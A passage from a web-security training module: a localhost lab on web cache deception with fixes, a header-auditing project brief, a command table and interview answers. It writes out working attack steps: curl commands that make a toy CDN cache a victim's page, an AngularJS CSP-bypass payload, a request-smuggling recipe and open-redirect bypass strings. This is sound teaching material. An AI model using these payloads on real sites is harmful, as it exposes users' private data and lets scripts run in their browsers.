- `vulnerable/proxy.py`: the toy CDN. Caches any GET whose path ends in `.css .js .png .jpg .gif .ico .svg .woff2`, key = path only.
- `patched/app.py`, `patched/proxy.py`: the fixes.
- `exploit/exploit.py`: victim logs in, clicks three lures, attacker re-fetches each anonymously.

**The bugs: two independent mistakes, each harmless alone:**

| Where | Line | Bug |
|---|---|---|
| `vulnerable/app.py` | 55 | Strips everything after `;` before routing (`/account;x.css` → `/account`) |
| `vulnerable/app.py` | 58 | **Prefix routing**: `route.startswith("/account")`, so `/account/abc.css` is the account page |
| `vulnerable/app.py` | 64 | The private page is sent with **no `Cache-Control`** |
| `vulnerable/proxy.py` | 52 | Decides cacheability by **URL shape only**: `path.lower().endswith(STATIC_EXT)` |
| `vulnerable/proxy.py` | 53 | **Cache key = path only**: no cookie, no `Vary` |
| `vulnerable/proxy.py` | 60–62 | Stores any 200, **ignoring `Cache-Control` and `Set-Cookie`** |

The bug only exists where the two **disagree**: the proxy says "this is a stylesheet", the origin says "this is the account page".

**The attack, step by step** (real output, run while writing this sheet, filtered to the interesting lines; always talk to the **proxy, 19063**):

1. Start both tiers and log the victim in:
```bash
cd modules/06-web-fundamentals/labs/web-cache-deception
python3 vulnerable/app.py 19062 &
python3 vulnerable/proxy.py 19063 19062 &
TOK=$(curl -si -X POST localhost:19063/login -d 'user=victim&password=hunter2' | grep -o 'session=[^;]*')
```
   POSTs are never cached (`X-Cache: BYPASS`). (`Server` and `Date` appear twice in responses because the toy proxy copies the origin's headers and Python adds its own. Ignore that.)
2. The normal `/account` page has no static extension, so it isn't stored. The vulnerable proxy labels every non-hit `MISS`, cacheable or not. Note what's missing: **no `Cache-Control`**.
3. **The victim clicks the lure** `/account/abc.css` (sent in an email or forum post). Their browser sends the cookie because it's a normal top-level navigation:
```
$ curl -si localhost:19063/account/abc.css -H "Cookie: $TOK"
HTTP/1.0 200 OK
X-Cache: MISS
```
   The origin ignored `/abc.css` and served the private page. The proxy saw `.css` and **stored it**. `MISS` = "fetched from the origin" (and stored).
4. **The attacker** fetches the same URL with **no cookie**:
```
$ curl -si localhost:19063/account/abc.css
HTTP/1.0 200 OK
X-Cache: HIT
<html><body><h1>Account: victim</h1><p>API key: AKIA-VICTIM-SECRET-0042</p></body></html>
```
   `HIT` = the origin was never asked. The anonymous attacker got the victim's page.
5. Why the victim must go first: a URL the victim never visited gives the attacker a redirect, which isn't cached:
```
$ curl -si localhost:19063/account/nocookie.css
HTTP/1.0 302 Found
Location: /login
X-Cache: MISS
```
   That's why the lure uses a **random, unique name**: it guarantees the victim's request creates the entry.
6. The other two path styles also work:
   - **Matrix parameters**: `"/account;xyz.css"`. The origin strips after `;` (line 55); the proxy doesn't. Quote it in the shell, since `;` separates commands.
   - **Encoded slash**: `/account/..%2fq.js`. A server that decoded `%2f` and normalized `..` would see `/q.js`; this origin doesn't decode, so it still sees the `/account` prefix, while the proxy sees `.js`.
7. Run the exploit: `python3 exploit/exploit.py 19063`. Real output (from `bash test.sh`; the hex names are random):
```
[*] lure /account/1baba6d3.css: victim=200 MISS  attacker=200 HIT  leak=YES
[*] lure /account;e0d7326d.css: victim=200 MISS  attacker=200 HIT  leak=YES
[*] lure /account/..%2fb6f452e7.js: victim=200 MISS  attacker=200 HIT  leak=YES
EXPLOIT SUCCEEDED: attacker read the victim's API key from the shared cache
```

**Proof that each bug alone is safe** (mix the tiers; real output):

Loose origin (`vulnerable/app.py`) + strict cache (`patched/proxy.py`):
```
[*] lure /account/a72e304a.css: victim=200 UNCACHEABLE  attacker=302 UNCACHEABLE  leak=no
[*] lure /account;0df8ca9d.css: victim=200 UNCACHEABLE  attacker=302 UNCACHEABLE  leak=no
[*] lure /account/..%2f0b7c51de.js: victim=200 UNCACHEABLE  attacker=302 UNCACHEABLE  leak=no
EXPLOIT FAILED
```
The origin still shows the page *to the victim*, but the patched proxy refuses to store it (no `Cache-Control: public`, and `text/html` on a `.css` URL).

Strict origin (`patched/app.py`) + aggressive cache (`vulnerable/proxy.py`):
```
[*] lure /account/76ca883f.css: victim=404 MISS  attacker=404 MISS  leak=no
[*] lure /account;f6bd47fb.css: victim=404 MISS  attacker=404 MISS  leak=no
[*] lure /account/..%2f7f7c4a64.js: victim=404 MISS  attacker=404 MISS  leak=no
EXPLOIT FAILED
```
`/account/x.css` is now a 404, so there's nothing private to cache.

**The fix, origin** (`patched/app.py`):

| Change | Why it helps |
|---|---|
| `route == "/account"` (exact match), and no more `;` stripping | `/account/x.css`, `/account;x.css`, `/account/..%2fx.js` all 404 |
| `Cache-Control: no-store, private` is the **default** on every response (including the login reply and the 302) | Secure by default: a developer must opt *in* to caching. Compliant caches, CDNs and the browser's back/forward cache won't store personal pages |
| `Cache-Control: public, max-age=3600` only on the real `/static/style.css` | The origin, which knows what's private, decides what's cacheable |
| `secrets.compare_digest` for the password; `SameSite=Lax` on the cookie | Extra hardening unrelated to the core bug (constant-time compare; cookie not sent on cross-site subrequests) |

**The fix, proxy** (`patched/proxy.py`, `storable()`):
```python
def storable(path, status, hdrs):
    h = {k.lower(): v for k, v in hdrs}
    if status != 200 or "set-cookie" in h:
        return 0                                       # (a)
    cc = parse_cc(h.get("cache-control"))
    if {"private", "no-store", "no-cache"} & cc.keys() or "public" not in cc:
        return 0                                       # (b)
    ttl = int(cc.get("s-maxage") or cc.get("max-age") or 0)
    ext = "." + path.rsplit(".", 1)[-1].lower() if "." in path.rsplit("/", 1)[-1] else ""
    if ext in EXT_TYPES and not h.get("content-type", "").startswith(EXT_TYPES[ext]):
        return 0  # deception armor                    # (c)
    return ttl                                         # (d)
```

| Rule | Why it helps |
|---|---|
| (a) only `200`, never a response with `Set-Cookie` | A response that sets a cookie is per-user by definition |
| (b) must say `public`; must not say `private` / `no-store` / `no-cache` | Obey the origin (RFC 9111) instead of guessing from the URL. Opt-in, not opt-out |
| (c) Content-Type must match the extension (`.css` → `text/css`, `.js` → `application/javascript`, …) | **"Cache Deception Armor"** (like Cloudflare's feature): a `.css` URL answered with `text/html` is refused, even if the origin wrongly said `public` |
| (d) store for `s-maxage`/`max-age` seconds, with an expiry check on read | Entries age out |
| `key(vary)` adds `Vary`-named request headers to the key | If the origin says `Vary: Cookie`, each cookie gets its own entry |

The extension no longer decides *whether* to cache; it's only a sanity check. The proxy now labels refusals `UNCACHEABLE`.

**What the fix doesn't cover:**
- **Cache poisoning** through unkeyed inputs (`X-Forwarded-Host` reflected into a page under a public key). Fix: strip such headers at the edge or add them to the key.
- An origin that marks private data `public` by mistake on a URL **without** a static extension (rule (c) can't catch that).
- Real CDNs configured to **override** origin headers ("Cache Everything" page rules). Treat CDN config as code and review it.
- The toy proxy keeps the first `Vary` value it sees per path; a real cache handles `Vary` changing over time.

**Detection ideas:**
- CDN logs: `cache_status=HIT` on paths that the origin routes to logged-in handlers (`/account/*`, `/settings/*`) with a static extension.
- Origin logs: logged-in 200 responses with `Content-Type: text/html` for URLs ending in `.css`/`.js`/`.png`.
- A synthetic monitor that requests `/<private-route>/probe.css` with a test account and alerts if the response is cacheable.

**What test.sh checks:** three runs, each with fresh origin (19062) and proxy (19063):
1. exploit vs `vulnerable/` app+proxy must exit **0** (key leaked),
2. exploit vs `patched/` app+proxy must exit **1**,
3. `exploit.py --legit` vs `patched/`: fetches `/static/style.css` twice; the second must be `200` with `X-Cache: HIT`. This proves the fix didn't just switch caching off.

Real output of the patched and legit runs:
```
== exploit vs patched ==
[*] lure /account/754e35c7.css: victim=404 UNCACHEABLE  attacker=404 UNCACHEABLE  leak=no
[*] lure /account;f2fc3f22.css: victim=404 UNCACHEABLE  attacker=404 UNCACHEABLE  leak=no
[*] lure /account/..%2fb9f0e08f.js: victim=404 UNCACHEABLE  attacker=404 UNCACHEABLE  leak=no
EXPLOIT FAILED
== static caching vs patched ==
static second fetch: 200 X-Cache=HIT
LEGIT CACHING OK
PASS
```
**Result here: PASS** (macOS, Python 3.15.3).

**Common mistakes:**

| Symptom | Cause | Fix |
|---|---|---|
| `Address already in use` | Servers from an earlier step still running | `kill %1 %2`, or `pkill -f "app.py 19062"; pkill -f "proxy.py 19063"` |
| Attacker gets `302 Found` | The victim never requested that exact URL first | Victim request (with cookie) first, then the anonymous one, same URL |
| Victim request says `HIT` with no secret | That URL was cached earlier | New random file name per attempt |
| No `X-Cache` header at all | You're talking to the origin (19062) | Use the proxy port 19063 |
| Patched proxy gives `legit=1` | You stopped caching everything | Static files must still be stored; obey `public, max-age` |
| `;` in a curl URL does something odd | The shell treats `;` as a command separator | Quote the URL |
| Your origin fix still leaks `/account;x.css` | You kept `split(";")` before the exact match | Route on the path as received |

**Stretch goals:** implement cache poisoning (reflect `X-Forwarded-Host` into a `<script src>` and poison `/static/app.js`, then fix it); add `Vary: Cookie` and watch the hit rate drop (why CDNs often ignore it); reproduce the `/static/..%2faccount` delimiter variant (proxy normalizes, origin doesn't).

### Project 06 (portfolio): `headercheck`, a browser-policy auditor

[project.md](../modules/06-web-fundamentals/project.md). **The problem:** most web misconfigurations are visible in response headers (reflected CORS, weak cookies, weak CSP, cacheable private responses, missing HSTS), but nobody checks every route, including redirects and error pages, on every deploy. Build a tool that replays routes against an app, **simulates browser enforcement**, and reports **exploitable** issues, not "header missing" noise.

**Must have:**
1. Input: a base URL plus a route list (or an OpenAPI file), optional auth (cookie or bearer token).
2. **CORS prober:** sends `Origin` variants per route (hostile, `null`, prefix/suffix tricks, http downgrade of the allowed origin, a preflight with `Authorization`), and uses a Fetch-spec-accurate CORS check (extend the lab's `browser_sim.py`) to decide if a *browser* would allow a credentialed cross-origin read.
3. **Cookie analyzer:** flags missing `Secure`/`HttpOnly`/`SameSite`, `Domain=` on session-like cookies; recommends `__Host-`.
4. **CSP evaluator:** flags `'unsafe-inline'` without nonce/hash, `'unsafe-eval'`, missing `object-src`/`base-uri`, wildcard or known-bypassable hosts (ship a small list of JSONP/Angular-hosting CDNs), and **static nonces** (fetch twice and compare).
5. **Cache analyzer:** flags logged-in responses without `no-store`/`private`; with a `--cdn` flag and permission, runs a **cache-deception probe** (`/<route>/probe-<rand>.css` with auth, then without).
6. Output: **SARIF** (findings show in GitHub code scanning) and a Markdown report with severity, evidence (raw request/response excerpt) and fix.
7. Exit non-zero on findings at or above a set severity, for CI.

**Nice to have:** a Fetch Metadata checker (forged cross-site `Sec-Fetch-*` headers: does the server enforce a resource isolation policy?); an HTTP/1.1 framing self-check against **your own staging** proxy (CL+TE rejected? duplicate CL rejected?), clearly marked unsafe for production; a diff mode comparing two deploys.

**Architecture:** routes file → request planner (variants per check) → HTTP engine (raw sockets + `http.client`, records exact bytes) → analyzers (`cors | cookies | csp | cache | fetch-metadata | framing (opt-in)`, each `(request, response) -> [Finding]`) → reporters (SARIF, Markdown, JSON).

**Milestones:** (1) HTTP engine + CORS analyzer with unit tests from Fetch spec examples; (2) cookie and CSP analyzers, tested against this module's labs; (3) cache-deception probe with Lab 06.2's toy CDN as the integration target; (4) SARIF + a GitHub Action; (5) write-up with a threat model of the tool itself (it handles credentials).

**A great version:** zero false positives on a hardened reference app, and finds every planted bug in a vulnerable fixture (ship both); each finding explains **the browser's decision** ("Chrome would allow `https://evil.example` to read this because ACAO is reflected and ACAC is true"); cache and framing probes are opt-in, rate-limited and use unique cache-busting paths so they never affect real users; tests pinned to spec sections.

**Interview pitch:** *"I built a tool that encodes the browser's enforcement logic, so it reports exploitable CORS and cache issues instead of generic header-missing noise, verified against vulnerable and patched fixtures."* Be ready to explain the CORS check, why `null` is dangerous, cache key vs unkeyed inputs, why the probes are designed not to hurt other users, and trade-offs (crawling vs route lists, credential handling, false positives, why SARIF).

---

## 5. Commands to remember

All lab commands run fine on a Mac or the `lab` VM (Python 3 + `curl`, standard library only). Run them from the lab folder.

| Command | What it does | Where |
|---|---|---|
| `python3 vulnerable/server.py 19061 &` | Start the CORS lab API | Mac or `lab`, cors lab folder |
| `curl -si -X POST localhost:19061/login -d '{"username":"alice","password":"alice-pw"}'` | Log alice in; shows the `Set-Cookie` | Mac or `lab` |
| `curl -si localhost:19061/api/account -H 'Origin: https://evil.example' -H "Cookie: $TOK"` | See what ACAO/ACAC the server returns for a hostile origin | Mac or `lab` |
| `curl -si -X OPTIONS URL -H 'Origin: …' -H 'Access-Control-Request-Method: PUT'` | Send a CORS preflight by hand | anywhere |
| `python3 exploit/exploit.py 19061` / `--legit` | Browser-simulated attack / check the real front-end still works | Mac or `lab` |
| `python3 vulnerable/app.py 19062 & python3 vulnerable/proxy.py 19063 19062 &` | Start the cache lab origin and proxy | Mac or `lab`, cache lab folder |
| `curl -si localhost:19063/account/abc.css -H "Cookie: $TOK"` then without the cookie | Manual cache deception; watch `X-Cache: MISS` then `HIT` | Mac or `lab` |
| `curl -si "localhost:19063/account;x.css"` | Matrix-parameter variant (quote the `;`) | Mac or `lab` |
| `python3 exploit/exploit.py 19063` / `--legit` | Cache deception attack / check static files still cache | Mac or `lab` |
| `bash test.sh` | Run one lab's check | Mac or `lab`, in the lab folder |
| `make test-labs M=06` | Run both Module 06 lab checks | Repo root (Linux or Mac) |
| `diff -u vulnerable/server.py patched/server.py` | See exactly what the fix changed | anywhere |
| `kill %1 %2` or `pkill -f "server.py 19061"` | Stop lab servers | Mac or `lab` |
| `for o in https://evil.example null …; do curl -s -o /dev/null -D - -H "Origin: $o" URL \| grep -i '^access-control-allow-origin' \|\| echo '(none)'; done` | Probe a target for reflected CORS | anywhere (authorized targets only) |
| `curl -sI URL \| grep -Ei 'cache-control\|set-cookie\|vary\|content-security-policy'` | Check caching, cookie and CSP headers | anywhere (authorized targets only) |

---

## 6. Defense in depth

| Control | Layer | Stops | Does NOT stop |
|---|---|---|---|
| **Exact-match CORS allowlist + `Vary: Origin`** | App / API gateway | Cross-origin reads of credentialed responses | CSRF (writes); XSS on an allowlisted origin; non-browser clients |
| **`SameSite=Lax/Strict` cookies** | Browser | Most CSRF, some XS-Leaks, cross-site credentialed fetches | Same-site attackers (sibling subdomains); state-changing GETs (Lax) |
| **`__Host-` cookie prefix** | Browser | Cookie tossing / fixation from subdomains and http | XSS on the host |
| **`HttpOnly`** | Browser | Cookie theft via XSS | XSS acting as the user |
| **HSTS (+ preload)** | Browser | SSL stripping, cookie leaks over http | First visit without preload; a compromised CA |
| **Strict CSP (nonce + `strict-dynamic`)** | Browser | Running most injected scripts | HTML injection/phishing, dangling markup, script gadgets, DOM XSS sinks in trusted code |
| **`frame-ancestors` / X-Frame-Options** | Browser | Clickjacking | — |
| **COOP / COEP / CORP** | Browser + process model | Cross-window attacks, Spectre-style reads, XS-Leaks | Bugs inside your own origin |
| **Fetch Metadata resource isolation** | App middleware | CSRF, XSSI, many XS-Leaks, cross-site subresource abuse | Same-site attackers; old browsers (fails open) |
| **Strict HTTP framing / HTTP/2 end-to-end** | Proxy + app | Request smuggling | App logic bugs |
| **Origin sends `Cache-Control: no-store, private`** | App | Cache deception, back/forward-cache leaks | Unkeyed-input poisoning |
| **Cache obeys `Cache-Control`, keys on all inputs** | CDN | Deception and poisoning | An origin that marks private data `public` |
| **Parse-once URL validation** | App | Allowlist bypass via parser differentials | Differences between your parser and the browser's |

---

## 7. Common mistakes

1. **"Fixing the CORS error"** by reflecting `Origin` with credentials, or adding `null` "for local testing" and shipping it. Both let any site read logged-in users' data.
2. **Thinking CORS protects the server.** CORS only limits what *browsers* let *pages* read. `curl` ignores it. Authentication and authorization must still happen on the server.
3. **Confusing site and origin.** Assuming `SameSite` protects you from `evil.bank.example`. It doesn't: that's same-site.
4. **Using `Domain=` on session cookies** "so it works on all subdomains". Now every subdomain (marketing CMS, status page, forgotten staging) is inside the session's trust boundary.
5. **A CSP with `'unsafe-inline'` or a long CDN allowlist**, then claiming XSS is "mitigated". It isn't: those policies are bypassable.
6. **Static or reused CSP nonces** (rendered once and cached by a CDN). An attacker reads the nonce and reuses it.
7. **Validating URLs with string operations** (`startswith`, regex) instead of parsing. `https://bank.example@evil.com/` passes.
8. **State-changing GET endpoints** (`/logout`, `/approve?id=`). `SameSite=Lax` sends cookies on top-level GETs, so they're CSRF-able.
9. **Letting the CDN decide cacheability by file extension** without `Cache-Control` from the origin. That's exactly Lab 06.2.
10. **Trusting `X-Forwarded-Host` / `X-Forwarded-For` from the internet** to build URLs or rate-limit. Attackers set them freely (cache poisoning, IP spoofing).
11. **Custom reverse proxies that pass both `Content-Length` and `Transfer-Encoding` through.** That's the setup for request smuggling.
12. **Sending security headers only on HTML pages**, while JSON APIs, error pages and redirects go out without `nosniff`, `Cache-Control` or CORP.

---

## 8. Interview questions, with short answers

**1. Define "origin" and "site". Give two URLs that are same-site but cross-origin, and say why it matters.**
Origin = (scheme, host, port). Site = scheme + registrable domain (eTLD+1, from the Public Suffix List). `https://app.bank.example` and `https://blog.bank.example` are cross-origin (different hosts) but same-site (both `bank.example`). SOP and CORS use *origin*; `SameSite` cookies and Fetch Metadata's `same-site` use *site*. So an attacker with XSS or a subdomain takeover on the blog counts as same-site, and even `SameSite=Strict` cookies for the app are sent with their requests. SameSite doesn't protect you from your own subdomains.

**2. What exactly does SOP prevent, and what does it allow?**
It prevents a script *reading* cross-origin data: fetch/XHR response bodies (unless CORS allows), the DOM of cross-origin frames, and cross-origin storage. It allows cross-origin *writes* (navigations, form submissions, requests from `<img>`/`<script>`) and *embedding* (running a cross-origin script, showing an image, framing a page unless `frame-ancestors`/XFO forbid it). Write gap → CSRF. Embed gap → XSSI/JSONP leaks and clickjacking. A few cross-origin window properties are reachable (`location` for writing, `postMessage`, `length`, `closed`), which several XS-Leaks use.

**3. Why can't `Access-Control-Allow-Origin: *` be used with credentials, and what goes wrong when developers work around it?**
The Fetch spec forbids it so a wildcard can only expose public data. Otherwise any website could read any logged-in user's data from that API. Developers hit a console error and "fix" it by reflecting `Origin` with `Access-Control-Allow-Credentials: true`. That's worse than the forbidden wildcard: every origin, including `null` from sandboxed iframes, can read authenticated responses. Fix: exact-match allowlist plus `Vary: Origin`.

**4. Walk me through a CORS preflight. What triggers one, and what must the server return?**
Any non-simple request: a method other than GET/HEAD/POST, a non-safelisted header (`Authorization`, `X-Requested-With`), or a Content-Type other than urlencoded, multipart or text/plain (so JSON triggers it). The browser first sends `OPTIONS` with `Origin`, `Access-Control-Request-Method` and `Access-Control-Request-Headers`, **without cookies**. The server must reply 2xx with a matching ACAO (and `ACAC: true` if the real request carries credentials), `Access-Control-Allow-Methods` including the method, and `Access-Control-Allow-Headers` including each requested header. `Max-Age` caches the answer. Only then is the real request sent, and its response is CORS-checked again. The preflight is the one case where CORS stops a request being *sent*, which is why "JSON-only + require `Content-Type: application/json`" is a partial (fragile) CSRF defense.

**5. "Our API uses JWTs in the Authorization header, so we don't need to worry about CORS or CSRF." Evaluate.**
Mostly right about CSRF: browsers don't attach `Authorization` automatically, so a cross-site form can't send the token. But check: (1) does the API *also* accept a session cookie (common with BFF patterns or legacy endpoints)? Then CSRF and CORS matter again. (2) Where's the token stored? In `localStorage` any XSS on the origin reads it, and permissive CORS plus XSS on any allowlisted origin can pivot. (3) A reflected-origin policy still lets other origins call the API if they hold a token (e.g. one leaked via Referer or logs). Low CSRF risk, but CORS hygiene and token storage still matter.

**6. Explain `SameSite=Lax` precisely. What doesn't it protect against?**
The cookie is sent on same-site requests and on cross-site **top-level navigations with a safe method** (GET/HEAD), like clicking a link. It's withheld on cross-site subresources (img, iframe, fetch) and cross-site POSTs. Chromium applies Lax by default to cookies without SameSite, with a temporary "Lax+POST" exception: such cookies are sent on top-level POSTs within **2 minutes** of being set. It doesn't protect: state-changing GETs; same-site attackers (sibling subdomains); cookies explicitly `SameSite=None`; client-side open redirects or gadget chains that turn a cross-site request into a same-site one. A strong default, not a replacement for CSRF tokens on sensitive actions.

**7. What do the `__Host-` and `__Secure-` prefixes guarantee?**
The browser enforces them when the cookie is *set*. `__Secure-`: must be set with `Secure` from a secure (https) origin. `__Host-`: also `Path=/` and **no** `Domain`, so it's host-only. This defeats cookie tossing: a sibling subdomain or an http MITM can't inject a `__Host-sid` your host will receive, which blocks session fixation and login CSRF via injected cookies. It doesn't protect against XSS on the host.

**8. Design a CSP for a server-rendered app with Google Analytics and a bundler-split React app.**
`script-src 'nonce-{random}' 'strict-dynamic' https: 'unsafe-inline'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'; report-to csp`. The per-response nonce goes on every `<script>` the server emits, including the GA loader. `'strict-dynamic'` lets those trusted scripts load further chunks and GA's own scripts without a host allowlist. `https:` and `'unsafe-inline'` are fallbacks for old browsers; modern browsers ignore them (`'unsafe-inline'` because of the nonce, `https:` because of `'strict-dynamic'`). `object-src 'none'` blocks plugins; `base-uri 'none'` stops `<base>` hijacking; `frame-ancestors` handles clickjacking. Roll out in Report-Only first, then enforce. Consider **Trusted Types** (`require-trusted-types-for 'script'`) for DOM XSS sinks. Avoid host allowlists: research shows most are bypassable through JSONP or Angular on allowlisted hosts.

**9. Name three ways to bypass `script-src 'self' https://cdnjs.cloudflare.com`.**
(1) Load an old AngularJS from cdnjs and use template injection: `<script src=https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js></script><div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>`. (2) A JSONP or user-controlled-JS endpoint on 'self' (`/api?callback=alert(1)//`), or an upload path serving user files as JS. (3) If `base-uri` is missing, inject `<base href=//evil>` so relative script URLs load from the attacker. Also: script gadgets in libraries already on the page, `'unsafe-inline'` if present, or dangling-markup exfiltration that needs no script.

**10. Explain CL.TE request smuggling at the byte level and how to prevent it.**
The front-end frames by `Content-Length`, the back-end by `Transfer-Encoding: chunked`. The attacker sets CL to cover the whole body, which is `0\r\n\r\n` followed by a partial request like `GET /admin HTTP/1.1\r\nX: x`. The front-end forwards it all. The back-end reads the zero-length chunk, ends the request, and treats the rest as the start of the next request on that pooled connection. The next user's request is appended, so the attacker's prefix runs with the victim's headers and cookies, or bypasses front-end ACLs. Prevention: HTTP/2 end-to-end; reject CL+TE together, duplicate CL, or obfuscated TE at both tiers (RFC 9112: a server *ought to* treat CL+TE as an error and must not forward both); close connections on framing errors; keep proxies patched; avoid custom HTTP parsers.

**11. Web cache poisoning vs web cache deception?**
Both exploit a mismatch between the cache key and the inputs that shape the response. **Poisoning:** the attacker gets a *malicious* response stored (via an unkeyed header like `X-Forwarded-Host` that the app reflects), served to *many victims*. Attacker → users. **Deception:** the attacker gets a *victim's private* response stored under a URL the attacker can request (`/account/x.css`), then reads it. Victim → attacker. Fix poisoning by keying on, or stripping, every input that affects the response. Fix deception with strict routing, `Cache-Control: no-store, private` on personal content, and caches that obey origin headers and check content-type.

**12. What is Site Isolation and why did Spectre make it necessary?**
Each site, including cross-site iframes, gets its own sandboxed renderer process, and the privileged browser process restricts each renderer to its own site's cookies and storage. Before, SOP was enforced by checks inside a shared renderer, so a cross-site iframe's data could sit in the same memory as attacker JS. Spectre showed JS can read arbitrary memory in its own process via speculative execution and cache-timing side channels, so in-process checks stopped being a boundary. Since then: process-per-site, CORB/ORB to keep sensitive cross-origin responses out of the attacker's process, CORP for opting out, reduced timer precision, and COOP+COEP "cross-origin isolation" as the price of `SharedArrayBuffer`.

**13. A redirect allowlist checks `url.startswith("https://app.example.com")`. Break it, then fix it.**
Breaks: `https://app.example.com.evil.net/`, `https://app.example.com@evil.net/` (userinfo), and depending on the downstream parser `https://app.example.com\@evil.net`. Fix: parse with the same parser the redirect uses; require `scheme == "https"`; check `hostname` against an exact set; reject userinfo, backslashes and control characters; for relative redirects require a single leading `/` not followed by `/` or `\`. Better: redirect to an identifier (`?next=orders`) mapped server-side to a path, so no user-controlled URL is ever emitted.

**14. What do Fetch Metadata headers give you, and how would you use them?**
Browsers attach `Sec-Fetch-Site` (same-origin / same-site / cross-site / none), `Sec-Fetch-Mode` (navigate / cors / no-cors / …), `Sec-Fetch-Dest` (document / image / script / …) and `Sec-Fetch-User`. They're "forbidden headers", so page JS can't forge them. A server-side Resource Isolation Policy rejects cross-site requests except simple top-level navigations. That blocks CSRF, XSSI and many XS-Leaks in a few lines, with no tokens. It fails open for old browsers that don't send the headers, so combine it with SameSite cookies and CSRF tokens on sensitive actions.

**15. Why is `X-Content-Type-Options: nosniff` still important?**
Without it, browsers may sniff content and run a response as script or render it as HTML even when labeled `text/plain` or `application/json`. A user-uploaded file becomes stored XSS, or a JSON response becomes a script for XSSI. `nosniff` forces the declared type to be respected for scripts and styles, and helps CORB/ORB classify responses to keep them out of cross-origin renderers. It costs nothing: send it on every response.

**16. You find `Access-Control-Allow-Origin: https://*.example.com` in a config. What happens?**
Nothing useful. ACAO doesn't support wildcards inside an origin, so the browser compares the literal string `https://*.example.com` with the page's origin, never matches, and blocks. Engineers who see it fail usually "fix" it in code with `origin.endswith(".example.com")` and reflection, which trusts every subdomain: XSS or a takeover on any of them is enough. Good answer: list exact origins, or if you must trust subdomains, use a strict anchored regex and keep an inventory of every subdomain as part of the trusted base.

---

## 9. If you remember nothing else

1. **Web bugs are disagreements between parsers.** Browser vs server (origin), proxy vs app (framing), CDN vs framework (URL meaning). Find the two parsers, then find where they disagree.
2. **Only the browser enforces SOP, CORS, SameSite and CSP.** The server only declares. `curl` ignores all of it, so none of it is server-side access control.
3. **SOP blocks reads, not writes or embeds.** Cross-site requests are still *sent* with cookies (subject to SameSite). CSRF lives in that gap; CORS doesn't close it.
4. **Never reflect `Origin` with credentials, and never allowlist `null`.** Use an exact-match set of origins, send no ACAO otherwise, and add `Vary: Origin`.
5. **Origin ≠ site.** SameSite works on *site*, so your own subdomains are "same-site" and get past it. Use `__Host-` + `Secure` + `HttpOnly` + `SameSite=Lax`, and no `Domain=`.
6. **CSP mitigates XSS, it doesn't fix it.** Use a fresh 128-bit+ nonce per response, `'strict-dynamic'`, `object-src 'none'`, `base-uri 'none'`. Host allowlists and `'unsafe-inline'` are bypassable.
7. **Since Spectre, the only real boundary in the browser is the process.** Site Isolation, ORB, CORP, COOP+COEP, and `nosniff` with correct Content-Types.
8. **Request smuggling = CL vs TE disagreement on a shared connection.** Use HTTP/2 end-to-end, reject (don't normalize) ambiguous framing at every tier, and close on framing errors.
9. **Cache bugs = cache key vs real inputs.** Poisoning: attacker → many victims via unkeyed inputs. Deception: victim → attacker via static-looking URLs. Origins should mark private responses `no-store, private`; caches should obey it and check Content-Type.
10. **Parse URLs once, with the parser that will act on them, and check the parsed parts.** Never validate a URL with `startswith` or a regex.
11. **Only test systems you own or are authorized to test.** Smuggling and cache-poisoning probes can hurt real users, which turns a test into an incident.
